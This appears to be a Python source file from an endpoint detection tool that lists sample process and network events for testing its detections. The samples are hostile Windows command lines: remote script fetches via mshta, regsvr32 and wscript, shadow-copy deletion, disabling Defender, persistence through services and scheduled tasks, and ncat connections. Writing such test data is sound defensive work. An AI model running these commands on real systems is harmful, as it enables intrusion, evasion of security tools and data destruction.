# -*- coding: utf-8 -*-
# ⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⣀⠤⠻⢿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⡇
# ⠀⠀⠀⠀⠀⠀⠀⠀⠀⡠⢊⣤⣄⣀⠀⠉⠛⠿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⠀
# ⠀⠀⠀⠀⠀⠀⠀⠀⢠⠁⣾⣿⠏⠀⠈⠲⣤⣄⣀⠈⠙⠛⠿⠿⣿⣿⣿⣿⠇⠀
# ⠀⠀⠀⠀⠀⠀⠀⠀⠈⢸⣿⣿⠀⠀⠀⠛⠈⠻⣿⣿⣶⣦⣤⣀⡀⠀⠉⠉⢂⠀
# ⠀⠀⠀⠀⠀⠀⠀⠀⠘⡈⠿⣿⡄⠀⠀⠀⠀⠀⢈⡟⠛⠛⠛⣛⡛⠛⠒⣦⡀⠃
# ⠀⠀⠀⠀⠀⠀⠀⠀⠀⠈⣦⣌⡙⠲⢤⣀⣠⣴⣿⡇⠀⠀⠀⠈⠁⠀⢀⣿⡗⠸
# ⠀⠀⠀⠀⠀⠀⠀⠀⠀⢀⣿⣿⣿⣶⣤⣉⠙⠻⠿⣿⣄⡀⠀⠀⠀⣠⣾⡿⢁⠃
# ⠀⠀⠀⠀⠀⠀⠀⠀⠀⢸⡟⠉⠿⢿⣿⣿⣿⣷⣶⣤⣌⣉⣙⠛⠛⠛⢋⠐⠁⠀
# ⠀⠀⠀⠀⠀⠀⢀⣀⡀⡿⠄⠘⠠⢀⠌⠉⠛⠻⠿⢿⣿⣿⣿⣿⡟⠁⠀⠀⠀⠀
# ⠀⣀⣤⣶⣾⣿⣿⣿⢻⣷⣀⠁⠀⡀⠀⠂⠤⢀⡀⡀⠀⠘⢹⡿⠀⠀⠀⠀⠀⠀
# ⠙⢿⣿⣿⣿⣿⣿⣿⣧⡻⣿⣷⣤⣀⠁⠐⠀⠀⠰⠀⣀⣀⣼⠁⠀⠀⠀⠀⠀⠀
# ⠀⠀⠉⠻⣿⣿⣿⣿⣿⣿⣮⣛⢿⣿⣿⣷⣦⣤⣤⣤⣤⣾⢣⣦⡀⠀⠀⠀⠀⠀
# ⠀⠀⠀⠀⠀⠙⠻⣿⣿⣿⣿⣿⣿⣾⣭⣽⣟⣛⣛⣛⣻⣥⣿⣿⣿⣦⠀⠀⠀⠀
# ⠀⠀⠀⠀⠀⠀⠀⠀⠉⠛⠿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣷⡀⠀⠀
# ⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠈⠉⠛⠛⠿⠿⠿⣿⣿⣿⣿⣿⣿⠿⠿⠓⠀⠀
# SIVA EDR
# Carlos Enrique Miguel Martinez 2027 - 2030

BUILTIN_EXAMPLES = (
    ("PROC-001", "powershell.exe", "powershell -EncodedCommand ZQB4AGE=", ""),
    ("PROC-002", "curl.exe", "curl https://example.invalid/file", ""),
    ("PROC-003", "wscript.exe", "wscript https://example.invalid/a.js", ""),
    ("PROC-004", "sample.exe", "sample.exe", r"C:\Users\analyst\Downloads\sample.exe"),
    ("PROC-005", "cmd.exe", "cmd /c sc create Demo binPath= demo.exe", ""),
    ("PROC-006", "cmd.exe", "cmd /c echo %payload:~0,4%", ""),
    ("PROC-007", "rundll32.exe", r"rundll32 C:\Users\analyst\AppData\Local\Temp\demo.dll,Run", ""),
    ("PROC-008", "regsvr32.exe", "regsvr32 /s /n /u /i:https://example.invalid/a.sct scrobj.dll", ""),
    ("PROC-009", "mshta.exe", "mshta https://example.invalid/a.hta", ""),
    ("PROC-010", "wmic.exe", "wmic process call create calc.exe", ""),
    ("PROC-011", "schtasks.exe", "schtasks /create /tn Demo /tr demo.exe", ""),
    ("PROC-012", "sc.exe", "sc create Demo binPath= demo.exe", ""),
    ("PROC-013", "net.exe", "net user Demo Password /add", ""),
    ("PROC-014", "vssadmin.exe", "vssadmin delete shadows /all", ""),
    ("PROC-015", "bcdedit.exe", "bcdedit /set recoveryenabled no", ""),
    ("PROC-016", "icacls.exe", "icacls C:\\Data /grant Users:F", ""),
    ("PROC-017", "taskkill.exe", "taskkill /f /im MsMpEng.exe", ""),
    ("PROC-018", "sc.exe", "sc stop WinDefend", ""),
    ("PROC-019", "reg.exe", r"reg add HKLM\Software\Policy /v DisableAntiSpyware /d 1", ""),
    ("PROC-020", "cmd.exe", r"cmd /c echo data > C:\Windows\System32\demo.txt", ""),
    ("PROC-021", "nmap.exe", "nmap -sV 192.0.2.10", ""),
    ("PROC-022", "powershell.exe", "Get-SmbShare", ""),
    ("PROC-024", "advanced_ip_scanner.exe", "advanced_ip_scanner.exe", ""),
    ("PROC-025", "ncat.exe", "ncat.exe 192.0.2.10 443", ""),
    ("PROC-074", "AnyDesk.exe", "AnyDesk.exe", ""),
    ("PROC-075", "AnyDesk.exe", "AnyDesk executable installed", r"C:\Program Files\AnyDesk\AnyDesk.exe"),
    ("PROC-076", "powershell.exe", r"AnyDesk.exe --install C:\ProgramData\AnyDesk", ""),
    ("PROC-087", "TeamViewer.exe", r"C:\Program Files (x86)\TeamViewer\TeamViewer.exe", r"C:\Program Files (x86)\TeamViewer\TeamViewer.exe"),
    ("PROC-088", "rustdesk.exe", r"%LOCALAPPDATA%\RustDesk\rustdesk.exe", r"C:\Users\analyst\AppData\Local\RustDesk\rustdesk.exe"),
    ("PROC-089", "rustdesk.exe", r"%TEMP%\rustdesk.exe", r"C:\Users\analyst\AppData\Local\Temp\rustdesk.exe"),
    ("NET-001", "sample.exe", "192.0.2.10:4444", ""),
    ("NET-002", "powershell.exe", "192.0.2.10:5985", ""),
)
